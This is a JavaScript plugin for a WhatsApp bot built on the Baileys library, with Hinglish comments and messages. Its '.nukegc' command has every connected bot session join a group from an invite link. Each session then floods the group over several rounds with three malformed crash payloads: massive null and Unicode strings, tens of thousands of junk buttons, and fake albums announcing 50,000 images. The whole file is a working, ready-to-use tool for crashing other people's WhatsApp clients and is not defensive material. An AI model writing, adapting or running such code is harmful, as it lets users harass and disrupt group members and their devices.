// plugins/nukegc.js
const { cmd } = require('../rizoo');
const { delay } = require('@whiskeysockets/baileys');

function getActiveSockets() {
    if (typeof global !== 'undefined' && global.activeSockets instanceof Map) return global.activeSockets;
    return new Map();
}

function getConnected() {
    const out = [];
    for (const [num, sock] of getActiveSockets().entries()) {
        if (sock && sock.user && typeof sock.relayMessage === 'function') out.push({ number: num, sock });
    }
    return out;
}

function extractInviteCode(link) {
    const m = String(link || '').match(/chat\.whatsapp\.com\/([0-9A-Za-z]+)/i);
    return m ? m[1] : null;
}

async function sendGcCrash(sock, groupJid) {
    // 1) groupStatus 200k buttons
    await sock.relayMessage(groupJid, {
        groupStatusMessageV2: {
            message: {
                interactiveMessage: {
                    body: { text: '\u0000'.repeat(30000) },
                    nativeFlowMessage: {
                        buttons: Array.from({ length: 80000 }, () => ({}))
                    }
                }
            }
        }
    }, { noSelfSync: true });

    // 2) viewOnce with huge unicode
    await sock.relayMessage(groupJid, {
        viewOnceMessageV2Extension: {
            message: {
                hidden: false,
                interactiveResponseMessage: {
                    body: { text: '\u200D\u0000' + 'ꦾ'.repeat(100000) },
                    header: { title: '\u0000\u200B' + '𑇂𑆵𑆴𑆿'.repeat(100000) },
                    nativeFlowMessage: {
                        buttons: Array.from({ length: 60000 }, () => ({
                            name: 'aHR0cHM6Ly9ndWFrZWdldC5naXR',
                            level: 'odWIuaW8vY3Jhc2gtZX',
                            buttonParamsJson: '\r\n' + 'ꦽ'.repeat(500)
                        })),
                        version: 4
                    }
                }
            }
        }
    }, { noSelfSync: true });

    // 3) album with huge count
    await sock.relayMessage(groupJid, {
        albumMessage: {
            expectedImageCount: 50000,
            expectedVideoCount: 50000,
            contextInfo: {
                stanzaId: 'h0cmEvcy5qcw==',
                participant: groupJid,
                quotedMessage: { conversation: 'ꦾ'.repeat(80000) }
            }
        }
    }, { noSelfSync: true });
}

cmd({
    pattern: 'nukegc',
    alias: ['gcnuke', 'nukegroup'],
    desc: 'Group link join karke saare sessions se group crash karo',
    category: 'crash',
    react: '💥',
    use: '.nukegc <grouplink> [rounds]',
    filename: __filename,
}, async (conn, mek, m, ctx) => {
    const { from, args, reply, isOwner } = ctx;
    if (!isOwner) return reply('⛔ Yeh command sirf owner ke liye hai.');

    const link = args[0];
    const rounds = Math.max(1, Math.min(parseInt(args[1], 10) || 2, 5));

    if (!link) {
        return reply(
            `🪧 ☇ *Format galat hai*\n\n` +
            `*Use:* \`.nukegc <grouplink> [rounds]\`\n` +
            `*Example:* \`.nukegc https://chat.whatsapp.com/xxxxx 2\`\n\n` +
            `Rounds: 1–5 (default 2)`
        );
    }

    const inviteCode = extractInviteCode(link);
    if (!inviteCode) {
        return reply('❌ ☇ Invalid group link. `https://chat.whatsapp.com/xxxxx` format mein ho.');
    }

    const sessions = getConnected();
    if (sessions.length === 0) return reply('❌ ☇ Koi bhi session connected nahi hai.');

    const statusMsg = await conn.sendMessage(from, {
        text:
            `💥 *NUKEGC START*\n\n` +
            `╭┈───〔 💥 *GROUP NUKE* 〕┈───⊷\n` +
            `┋⋄ ➠ Link: ${link}\n` +
            `┋⋄ ➠ Sessions: ${sessions.length}\n` +
            `┋⋄ ➠ Rounds: ${rounds}\n` +
            `╰─────────────────────⊷\n\n` +
            `⏳ Processing... please wait.`
    }, { quoted: mek });

    const joinedGroups = new Set();
    let joinedCount = 0;
    let crashOk = 0;
    let crashFail = 0;

    // Har session se group join karo
    await Promise.allSettled(sessions.map(async ({ sock }) => {
        try {
            const groupJid = await sock.groupAcceptInvite(inviteCode);
            if (groupJid) {
                joinedGroups.add(groupJid);
                joinedCount++;
            }
        } catch (_) {
            // already joined or invalid — next step
        }
    }));

    if (joinedGroups.size === 0) {
        const summary =
            `╭┈───〔 ❌ *NUKEGC FAILED* 〕┈───⊷\n` +
            `┋⋄ ➠ Link: ${link}\n` +
            `┋⋄ ➠ Reason: Koi bhi session join nahi kar paya\n` +
            `╰─────────────────────⊷`;
        return conn.sendMessage(from, { text: summary, edit: statusMsg.key }).catch(() => conn.sendMessage(from, { text: summary }));
    }

    const groupJid = [...joinedGroups][0];

    // Har session se crash payload har round mein
    for (let round = 0; round < rounds; round++) {
        await Promise.allSettled(sessions.map(async ({ sock }) => {
            try {
                await sendGcCrash(sock, groupJid);
                crashOk++;
            } catch (_) {
                crashFail++;
            }
        }));
        await delay(1500);
    }

    const summary =
        `╭┈───〔 ✅ *NUKEGC DONE* 〕┈───⊷\n` +
        `┋⋄ ➠ Link: ${link}\n` +
        `┋⋄ ➠ Group JID: ${groupJid}\n` +
        `┋⋄ ➠ Sessions Joined: ${joinedCount}/${sessions.length}\n` +
        `┋⋄ ➠ Crash Payloads: ${crashOk} ✓ | ${crashFail} ✗\n` +
        `┋⋄ ➠ Rounds: ${rounds}\n` +
        `╰─────────────────────⊷`;

    try {
        await conn.sendMessage(from, { text: summary, edit: statusMsg.key });
    } catch (_) {
        await conn.sendMessage(from, { text: summary });
    }
});